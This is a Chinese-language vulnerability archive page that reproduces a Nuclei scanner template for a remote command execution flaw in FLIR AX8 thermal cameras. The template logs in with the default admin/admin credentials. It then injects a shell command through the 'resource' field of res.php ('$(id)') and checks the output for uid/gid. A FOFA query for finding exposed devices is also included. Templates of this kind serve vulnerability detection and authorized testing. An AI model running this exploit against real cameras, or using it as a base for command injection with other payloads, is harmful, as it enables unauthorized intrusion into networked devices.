---
title: 'flir-ax8-rce: FLIR-AX8 res.php - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: flir
product: FLIR-AX8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/flir-ax8-rce.yaml
biupoc_url: https://poc.biu.life/ti/gOhTtilkGcF6JMfWSzK34o6UUO1qB8KzddHs0_it2MpSrG9rJaEJtWrJ6UfqK2xU1Tzl6nE5R1hZSzEVAHOflZdwJGzRPoMvkJyNUM80
references:
- https://www.exploit-db.com/exploits/45602
- https://nvd.nist.gov/vuln/detail/CVE-2022-37061
- https://www.rapid7.com/db/modules/exploit/linux/http/flir_ax8_unauth_rce_cve_2022_37061/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-37061.yaml
- https://neroteam.com/blog/flir-ax8-vulnerability-report
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2018-5491.php
- https://packetstormsecurity.com/files/169701/FLIR-AX8-1.46.16-Remote-Command-Injection.html
- https://www.exploit-db.com/exploits/52240
- https://s4e.io/tools/flir-ax8-remote-code-execution
- https://zhongshendoushuizhao.github.io/2018/11/21/FLIR_AX8_Thermal_Camera_RCE/
---

# flir-ax8-rce: FLIR-AX8 res.php - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gOhTtilkGcF6JMfWSzK34o6UUO1qB8KzddHs0_it2MpSrG9rJaEJtWrJ6UfqK2xU1Tzl6nE5R1hZSzEVAHOflZdwJGzRPoMvkJyNUM80) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：FLIR-AX8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Remote Command Execution vulnerability in the FLIR-AX8 res.php file, the attacker obtains server permissions after logging in to the background with the default password.

## PoC

```yaml
id: flir-ax8-rce

info:
  name: FLIR-AX8 res.php - Remote Code Execution
  author: momika233
  severity: critical
  description: |
    Remote Command Execution vulnerability in the FLIR-AX8 res.php file, the attacker obtains server permissions after logging in to the background with the default password.
  reference:
    - https://www.exploit-db.com/exploits/45602
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/iot/%E8%8F%B2%E5%8A%9B%E5%B0%94/FLIR-AX8%20res.php%20%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
  classification:
    cpe: cpe:2.3:o:flir:flir_ax8_firmware:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="FLIR-FLIR-AX8"
    product: flir_ax8_firmware
    vendor: flir
  tags: flir-ax8,rce,exploitdb,iot,sensor,authenticated,vuln
variables:
  username: admin
  password: admin

http:
  - raw:
      - |
        POST /login/dologin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        user_name={{username}}&user_password={{password}}
      - |
        POST /res.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        action=node&resource=$(id)

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - contains_all(to_lower(header_1), 'text/html','phpsessid','showcameraid')
          - contains(body_1, 'success')
          - status_code_1 == 200 && status_code_2 == 200
        condition: and

      - type: regex
        part: body_2
        regex:
          - 'uid=([0-9(a-z)]+) gid=([0-9(a-z)]+)'

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        part: body_2
        regex:
          - 'uid=([0-9(a-z)]+) gid=([0-9(a-z)]+)'
# digest: 4a0a00473045022100a892f5778e88a8a5181dc23d0cd055da617ed13de3e3f9516597ec09ecaca47c02201ca5f497e6eb84e88b33b18eec1302e1aa169ab9d722091822958734e5ee87ea:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_flir-ax8-rce-flir-ax8-res-php-remote-code-execution.yaml`](../../pocs/2025/2025_flir-ax8-rce-flir-ax8-res-php-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/flir-ax8-rce.yaml
- https://www.exploit-db.com/exploits/45602
- https://nvd.nist.gov/vuln/detail/CVE-2022-37061
- https://www.rapid7.com/db/modules/exploit/linux/http/flir_ax8_unauth_rce_cve_2022_37061/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-37061.yaml
- https://neroteam.com/blog/flir-ax8-vulnerability-report
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2018-5491.php
- https://packetstormsecurity.com/files/169701/FLIR-AX8-1.46.16-Remote-Command-Injection.html
- https://www.exploit-db.com/exploits/52240
- https://s4e.io/tools/flir-ax8-remote-code-execution
- https://zhongshendoushuizhao.github.io/2018/11/21/FLIR_AX8_Thermal_Camera_RCE/
